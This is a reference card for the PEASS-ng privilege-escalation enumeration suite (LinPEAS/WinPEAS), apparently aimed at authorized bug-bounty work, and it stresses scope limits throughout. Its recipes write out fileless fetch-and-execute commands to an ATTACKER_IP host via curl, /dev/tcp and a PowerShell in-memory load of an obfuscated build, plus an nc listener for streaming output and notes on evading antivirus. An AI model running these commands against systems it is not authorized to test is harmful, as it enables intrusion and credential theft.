---
name: "peass"
categories:
  - blackarch-scanner
version: "20261024.8bdcb412.r0.g1c08940"
homepage: "https://github.com/carlospolop/PEASS-ng"
packaged-by: [blackarch, kali]
blackarch-builddate: "2026-10-31"
build-system: scripts
license: MIT
meta-checked: "2026-11-09"
github-repo: "carlospolop/PEASS-ng"
github-stars: 20778
github-pushed: "2026-11-07"
github-archived: false
github-issues: 0
github-match: "exact"
gh-checked: "2026-11-07"
worth: 8.8
worth-basis: "full (activity+popularity+recency+adoption)"
worth-checked: "2026-11-09"
github-commits-year: 482
gh-activity-checked: "2026-11-09"
last-refresh: "2026-12-03"
---

# peass

> Privilege-escalation enumeration suite: LinPEAS for Linux/macOS, WinPEAS for Windows.

## What it's for

PEASS-ng (Privilege Escalation Awesome Scripts SUITE) is a family of local privilege-escalation enumeration tools by Carlos Polop. LinPEAS is a POSIX-shell script (`/bin/sh`-compatible) that sweeps a Linux/Unix/macOS host for possible local privilege escalation paths — misconfigurations, credentials, sudo rules, SUID binaries, kernel-specific issues — and prints them color-coded, with the strongest candidates highlighted in red/yellow. WinPEAS ships as .NET executables (x86/x64/anyCPU, plain and obfuscated builds) plus a `.bat` fallback for locked-down hosts. The scripts only enumerate: they surface and explain likely escalation paths but never exploit them. Three linpeas builds exist — `linpeas.sh` (default), `linpeas_fat.sh` (all checks plus embedded third-party tools) and `linpeas_small.sh` (essentials only). The `peass` package installs `linpeas`/`linpeas_fat` commands and the winPEAS binaries under `/usr/share/windows/peass/`.

## Typical use cases

### Full local enumeration on a Linux host

Run every check and capture the colored output for review.

```
./linpeas.sh -a > /tmp/linpeas.txt
less -r /tmp/linpeas.txt
```

Outcome: after roughly 5-10 minutes writes the full report to a file; `less -r` re-renders the ANSI colors so red/yellow-flagged lines (the highest-probability escalation paths) stand out. `-a` adds the slower checks — one minute of process monitoring, deeper hash hunting and per-user `su` brute force with the top 2000 passwords — which is noisy, so omit it where stealth matters.

### Run only selected checks

Keep long-running audits targeted by naming check groups.

```
./linpeas.sh -o software_information,interesting_files,api_keys_regex
```

Outcome: executes only the listed check groups instead of the whole sweep and prints just those sections — a much faster, smaller report for repeat audits.

### Stealthy fast pass

Skip time-consuming checks and write nothing to disk.

```
./linpeas.sh -s
```

Outcome: superfast/stealth mode bypasses the slow checks and creates no files during the run, trading completeness for speed and footprint.

### Enumerate an offline filesystem image

Point linpeas at a mounted directory instead of the running system, e.g. extracted firmware.

```
bash ./linpeas.sh -f /mnt/firmware-root
```

Outcome: linpeas analyzes the files under the given folder as if they were the live filesystem and reports the escalation paths it would find at boot — for targets that cannot run the script themselves.

### Enumerate a Windows host

Run the WinPEAS binary or batch fallback.

```
.\winPEASx64.exe
winPEAS.bat
```

Outcome: WinPEAS prints its color-coded Windows enumeration (services, registry autologons, scheduled tasks with creds, writable paths); the executables need .NET, the `.bat` runs everywhere else. On distro installs the binaries live under `/usr/share/windows/peass/`.

Corpus-grounded (the suite's linpeas/winpeas artifacts are the deployed surface) and verified against the upstream linPEAS and winPEAS READMEs.

## Bug bounty workflow with PEASS

PEASS is a **post-foothold** tool. It becomes relevant only after you already have code execution on an in-scope host — an RCE finding, an SSRF chained to a shell, a deserialization pop, a compromised service account. Everything below assumes that foothold is itself authorized and in scope. Four facts shape the whole workflow:

1. **PEASS enumerates; it never exploits.** Every red line is a *candidate* path, not a confirmed one. The script reads config, checks permissions, and pattern-matches — it does not escalate. The finding is the escalation you then prove by hand, with PEASS as the thing that pointed you at it.
2. **A shell is not a licence to read everything.** On a shared, multi-tenant, or production host, LinPEAS's default sweep reads history files, environment blocks, cloud metadata, other users' process arguments, world-readable config, and attempts `sudo -l`. On someone else's prod box that is *exactly* the kind of over-collection many programs forbid. The foothold proves impact; local enumeration can quietly exceed the authorization that got you the foothold.
3. **The noisiest options are opt-in — leave them off unless you need them.** `-a` adds a one-minute process monitor and a `su` brute force against other users with the top-2000 passwords (super noisy, and account-lockout risk on hardened PAM). `-t` runs an active network scan and *writes files to disk*. Neither belongs on a first pass against a live target.
4. **PEASS output is sensitive loot.** Its report routinely contains cleartext credentials, API keys, tokens, and private key paths harvested from the host. That file is now a secrets dump: handle, transfer, and store it accordingly, and never paste it into a third-party service.

### Phase 0 — Decide whether you should escalate at all

Getting a shell does not mean the program wants you rooting the box. Before running anything, answer three questions from the program policy:

- Does the scope permit local privilege escalation and post-exploitation, or does it cap you at "demonstrate RCE"? Many programs explicitly stop you at proof-of-execution (`id`, a benign canary file) and treat further enumeration as out of bounds.
- Is this a dedicated/CTF-style target you fully control, or shared production infrastructure with other tenants' data? The former tolerates a full `-a` sweep; the latter demands the minimum.
- Do you actually need escalation to show impact? If the RCE PoC already proves critical impact, a full LinPEAS dump adds risk without adding severity.

If escalation is in scope, prefer the **least-invasive** configuration that proves the path. On shared hosts that usually means `-s` (stealth, nothing written to disk) and a *targeted* `-o` group set, not the firehose.

### Phase 1 — Get it on the box at the right footprint

Prefer fileless delivery so you leave nothing on disk. LinPEAS runs straight from a pipe:

```bash
# Victim pulls from your staging host and executes in memory
curl -L http://ATTACKER_IP/linpeas.sh | sh
# or, no outbound DNS/HTTP stack needed, via a raw TCP read:
cat < /dev/tcp/ATTACKER_IP/80 | sh
```

To keep a colored copy for the report without touching persistent disk, write to tmpfs and stream a plain copy back:

```bash
# Victim: capture to RAM-backed tmpfs, mirror to your listener
curl -s http://ATTACKER_IP/linpeas.sh | sh | tee /dev/shm/linpeas.out
nc -lvnp 9002 | tee linpeas.out            # Host: catch the stream
```

If you must stage a binary (no interpreter, or you want the self-contained release), the project ships `linpeas_linux_amd64`/`linpeas_linux_arm64` binaries and the three shell variants (`linpeas.sh`, `linpeas_fat.sh` with embedded third-party tools, `linpeas_small.sh`). Pull from the **release** URL, not a random mirror.

### Phase 2 — Run at a noise level matched to the environment

Pick the mode deliberately:

```bash
# Shared/production host — stealth, disk-free, fast:
./linpeas.sh -s
# Targeted repeat pass — only the groups you care about:
./linpeas.sh -o users_information,software_information,interesting_files
# Dedicated target you control — everything except the slow regex hunt:
./linpeas.sh -a | tee /dev/shm/linpeas.txt
# Deep secret hunt (slow: minutes to hours, hundreds of API-key regexes):
./linpeas.sh -r
```

A default run is ~4 minutes; `-a` is 5-10. Reserve `-a` and `-r` for hosts where noise and runtime are acceptable. Never run `-a` where `su` brute force could lock real accounts, and never run `-t` (active network scan, writes to disk) unless network recon from that host is explicitly in scope — see Phase 5.

### Phase 3 — Triage the red/yellow highlights first

LinPEAS color-codes by likelihood: a **red/yellow** highlight marks a line it rates ~95% likely to be a genuine privilege-escalation vector; plain **red** means "look at this." Re-render colors with `less -r`. Read the report top-down but chase the highlights first. The high-value sections, roughly in payout order:

- **`sudo -l` output and sudoers rules** — a misconfigured `NOPASSWD`, a wildcard, or a GTFOBins-able allowed binary is often an instant root.
- **SUID/SGID binaries and Linux capabilities** — anything non-standard, cross-referenced against GTFOBins.
- **Writable cron jobs, systemd units, timers, service files, and `PATH` entries** — a writable script that root runs on a schedule.
- **Cleartext credentials** — in history files, config files, env, backup files, `.git`, database configs; plus private keys with weak permissions.
- **Cloud credentials and metadata** — IMDS reachability, mounted cloud config, instance-role tokens (the bridge from a single host to a whole cloud account — see Phase 5).
- **Container/escape indicators** — docker socket, privileged flags, capabilities like `CAP_SYS_ADMIN`, host mounts.
- **Kernel/distro version vs. known exploits** — treated with the most skepticism (next phase).

### Phase 4 — Validate one clean path by hand before claiming it

A red line is a lead. Pick the *single cleanest* path and prove it manually:

- For a sudo/SUID/capability path, run the actual GTFOBins technique and capture the `id`/`whoami` before and after.
- For a writable-cron path, show the write and the resulting execution.
- **Treat kernel-exploit suggestions as the last resort.** LinPEAS flags candidate kernel CVEs from version strings; public PoCs frequently panic or hang the box. On production that is a stability incident, not a finding. Prefer a config-based escalation; only reach for a kernel exploit with explicit authorization and on a host you can afford to crash.

### Phase 5 — Cloud and container surfaces (where a host becomes an account)

On cloud instances, LinPEAS's `cloud` checks probe the instance metadata service and look for provider credentials and roles. This is the highest-leverage pivot in modern bounties: a single in-scope host that can reach `169.254.169.254` and carries an over-permissioned instance role can turn RCE-on-one-box into account-wide impact. But:

- The `-t` option performs an **active network scan and connectivity checks and writes files to disk** — only use it if scanning the internal network from that host is in scope. Internal network mapping is a classic scope violation even from an authorized foothold.
- Metadata/role credentials are live secrets. Prove reach and minimal impact (list what the role can touch within scope); do not pivot into other systems unless the program explicitly permits lateral movement.

### Phase 6 — Diff across hosts or over time

PEASS has no built-in snapshot/diff mode, but its text output diffs cleanly. Two uses:

```bash
# Same host before/after a change, or two hosts in the same fleet:
diff <(sort -u host-a.out) <(sort -u host-b.out)
```

Diffing a fleet's LinPEAS outputs surfaces the one misconfigured host; diffing before/after a program ships a fix confirms remediation for your retest. Strip ANSI first (`sed -r 's/\x1b\[[0-9;]*m//g'`) so color codes don't drown the diff.

## Where the money is with PEASS

PEASS itself pays nothing — the payout is the escalation or secret it points you at, reported as impact on top of an in-scope foothold. Priorities, with the section that reaches each class and the realistic bounty framing:

| Priority | Finding class | PEASS section that reaches it | Typical severity | Bounty note |
|---|---|---|---|---|
| 1 | Cloud instance-role creds / IMDS reachable | `cloud` checks | High–Critical | One host → whole account; the modern big-ticket pivot |
| 2 | Cleartext secrets in files/env/history | `interesting_files`, `-r` regex | High–Critical | Report validity, redact in write-up |
| 3 | Sudo misconfig (`NOPASSWD`, GTFOBins) | `sudo -l` / users_information | High | Cleanest, most reproducible root |
| 4 | SUID/SGID + capabilities abuse | software_information | High | Cross-ref GTFOBins; stable PoC |
| 5 | Writable cron/systemd/service/PATH | procs_crons_timers_srvcs_sockets | High | Show write → root execution |
| 6 | Container escape (docker.sock, privileged, host mounts) | `container` checks | High–Critical | Escape to host = scope-expanding impact |
| 7 | Private keys / weak file perms | interesting_files | Medium–High | Validate the key actually unlocks something in scope |
| 8 | Kernel/distro vs known CVE | software_information | Varies | Last resort; crash risk makes it low-value on prod |

The two best risk/reward rows are #1 and #3: cloud-role credentials because they convert a single-host RCE into account-level impact that reprices the whole report, and sudo misconfigurations because they give a clean, deterministic, low-risk root that triagers accept without argument. Kernel exploits (#8) sit at the bottom despite high severity — the stability risk on production rarely justifies them in a bounty context.

## Command recipes

Flag names below are verified against the upstream linPEAS and winPEASexe READMEs. Each block pairs the command with what you should see and its footprint.

```bash
# Stealth default — no disk writes, no su login attempts, ~4 min
./linpeas.sh -s
#   -> colored report to stdout only. Safest first pass on a shared/prod host.
#      -s (superfast & stealth) bypasses some time-consuming checks and writes
#      nothing to disk. Default LinPEAS already avoids su-based checks.
```

```bash
# Full sweep on a host you control — everything except the slow regex hunt
./linpeas.sh -a | tee /dev/shm/linpeas.txt
#   -> adds a 1-min process monitor, deeper hash hunting, and a `su` brute force
#      against other users with the top-2000 passwords. SUPER NOISY and can lock
#      accounts. Never on multi-tenant production.
```

```bash
# Targeted group selection — fast, repeatable, minimal reads
./linpeas.sh -o users_information,software_information,interesting_files,api_keys_regex
#   -> runs only the named check groups. Valid groups:
#      system_information, container, cloud,
#      procs_crons_timers_srvcs_sockets, network_information,
#      users_information, software_information, interesting_files,
#      api_keys_regex  (comma-separated, no spaces).
```

```bash
# Deep secret / API-key hunt across the filesystem (SLOW)
./linpeas.sh -r
#   -> enables the regex engine: hundreds of platform API-key patterns over the
#      filesystem. Takes minutes to hours. Run it when you can afford the time
#      and the extra reads are in scope. (-a does NOT include regex.)
```

```bash
# Password-aware run — feed a known password for sudo -l and su checks
./linpeas.sh -P 'KnownPassw0rd'
#   -> uses the supplied password for `sudo -l` and to try su into other users.
#      Only when you legitimately hold that credential; this attempts logins.
```

```bash
# Offline filesystem / firmware analysis — no execution on a live target
bash ./linpeas.sh -f /mnt/firmware-root
#   -> searches passwords and file-permission misconfigs inside the given folder
#      as if it were the live root. Ideal for extracted firmware or a mounted
#      image; touches no running system.
```

```bash
# Fileless delivery from a staging host
curl -L http://ATTACKER_IP/linpeas.sh | sh
cat < /dev/tcp/ATTACKER_IP/80 | sh          # raw-TCP variant, no curl needed
#   -> executes in memory; nothing persists. Serve linpeas.sh from the release
#      artifact, not an untrusted mirror.
```

```bash
# Windows foothold — run WinPEAS from memory (PowerShell), no disk write
$wp = [System.Reflection.Assembly]::Load([byte[]](Invoke-WebRequest \
      "http://ATTACKER_IP/winPEASany_ofs.exe" -UseBasicParsing | \
      Select-Object -Expand Content))
[winPEAS.Program]::Main("")
#   -> loads winPEASany_ofs.exe (the obfuscated release build) into memory and
#      runs it. Put the winPEAS args inside Main("..."). Obfuscated builds may
#      rename the entry class — check $wp.EntryPoint first. .NET >= 4.5.2 needed.
```

```bash
# WinPEAS targeted run / logged output
.\winPEASany_ofs.exe systeminfo userinfo       # only those checks
.\winPEASany_ofs.exe log                        # write to out.txt instead of stdout
.\winPEASany_ofs.exe domain                     # include domain enumeration
.\winPEASany_ofs.exe notcolor                   # strip ANSI (for redirection)
#   -> a bare `.\winPEASany_ofs.exe` runs all checks (noisy; the README flags it
#      as CTF-grade). `-lolbas` and `-linpeas=<url>` add the slower extra checks.
```

## Pitfalls, noise and scope discipline

- **Running local enum when the program only wanted proof-of-RCE.** The single most common scope breach with PEASS: you got a shell, so you root the box — but the policy capped you at demonstrating execution. Check scope *before* enumerating. A benign `id`/canary may be the whole authorized PoC.
- **A full `-a` on shared production.** The `su` brute force (top-2000 passwords against real accounts) can lock users out and is unmistakably hostile in logs; the process monitor writes a temp file. Use `-s` on anything multi-tenant; reserve `-a` for hosts you own.
- **`-t` network scanning from a foothold.** `-t` actively scans and probes connectivity *and writes files* — internal network mapping from an authorized host is still out of scope on most programs unless lateral movement is explicitly allowed. Leave it off by default.
- **Treating red lines as findings.** LinPEAS rates probability; it does not confirm exploitability. Report the escalation you *validated by hand*, with before/after proof — not "LinPEAS flagged X."
- **Firing kernel-exploit PoCs on live targets.** Version-matched kernel CVEs from LinPEAS are candidates; public exploit code often panics the host. On production that is an availability incident. Prefer config-based paths; use kernel exploits only with explicit authorization on disposable hosts.
- **Leaking the loot.** The LinPEAS/WinPEAS report is a secrets dump (tokens, keys, creds). Don't paste it into online ANSI viewers, pastebins, or "scan my output" services. Transfer over the same authorized channel, store encrypted, redact in the write-up.
- **Trusting the binary's provenance.** Pull WinPEAS/LinPEAS from the project's official releases; obfuscated builds and random mirrors are a supply-chain risk. Verify you're running the release artifact you think you are.
- **AV/EDR on the Windows path.** `winPEASany_ofs.exe` is the obfuscated build precisely because the plain one is widely signatured; even so, the download-to-disk route is "super noisy" per upstream. Prefer in-memory load, and expect telemetry regardless.
- **The repo moved orgs.** The project now lives under the `peass-ng` GitHub org (the old `carlospolop/PEASS-ng` path redirects); release URLs use `peass-ng`.

## Reporting evidence

PEASS is an enumeration enabler, so the report is the validated escalation it led to, with a reproducible trail from foothold to proven impact:

- **The authorized foothold** first: the in-scope RCE/SSRF/etc. finding and its PoC, establishing you were legitimately on the host.
- **The specific escalation path**, not the whole dump: the exact sudo rule / SUID binary / writable unit / credential that PEASS surfaced, quoted minimally.
- **Manual validation**: the hand-run exploitation of that one path with `id`/`whoami` (or Windows equivalent) **before and after**, proving escalation — this is the evidence, not the PEASS highlight.
- **For secret/credential findings**: proof the credential works against the in-scope target (one minimal authenticated call), with the secret **redacted** in the report body, and where on the host it was found.
- **For cloud-role findings**: that the instance metadata was reachable and what the role can touch *within scope* — demonstrate the pivot's impact without ranging beyond the program.
- **Footprint statement**: which mode you ran (`-s` vs `-a`), whether anything was written to disk, and that you stayed within authorized scope and did not run active network scanning (`-t`) or account brute force unless permitted — pre-empts the "what did you touch" question.
- Keep the raw PEASS output as working notes, handled as secrets; attach only the redacted excerpts needed to reproduce the single reported path.

## References

- PEASS-ng — project repository (moved to the `peass-ng` org; `carlospolop/PEASS-ng` redirects) — https://github.com/peass-ng/PEASS-ng
- LinPEAS README — flags, check groups, color legend, remote/fileless run patterns — https://github.com/peass-ng/PEASS-ng/tree/master/linPEAS
- LinPEAS README (raw) — verified flag text (`-s`, `-a`, `-e`, `-t`, `-r`, `-o`, `-P`, `-f`, `-d`, `-p`, `-i`, `-F`, `-w`, `-L`, `-M`, `-q`, `-N`) — https://raw.githubusercontent.com/peass-ng/PEASS-ng/master/linPEAS/README.md
- WinPEAS (.exe) README — arguments (`log`, `domain`, `notcolor`, `wait`, `debug`, `-lolbas`, `-linpeas`, `searchall`), in-memory load one-liners, `.NET >= 4.5.2`, release binary names — https://github.com/peass-ng/PEASS-ng/tree/master/winPEAS/winPEASexe
- PEASS-ng releases — `linpeas.sh`, `linpeas_linux_amd64`, `winPEASany_ofs.exe` and other artifacts — https://github.com/peass-ng/PEASS-ng/releases
- GTFOBins — Unix binary abuse reference for validating SUID/sudo/capability paths — https://gtfobins.github.io
- LOLBAS — Windows living-off-the-land binaries (WinPEAS `-lolbas` check) — https://lolbas-project.github.io

*Research supplement added 2026-12-03, grounded in the PEASS-ng repository and the verified linPEAS and winPEASexe READMEs at https://github.com/peass-ng/PEASS-ng (model: claude-opus-4-8).*
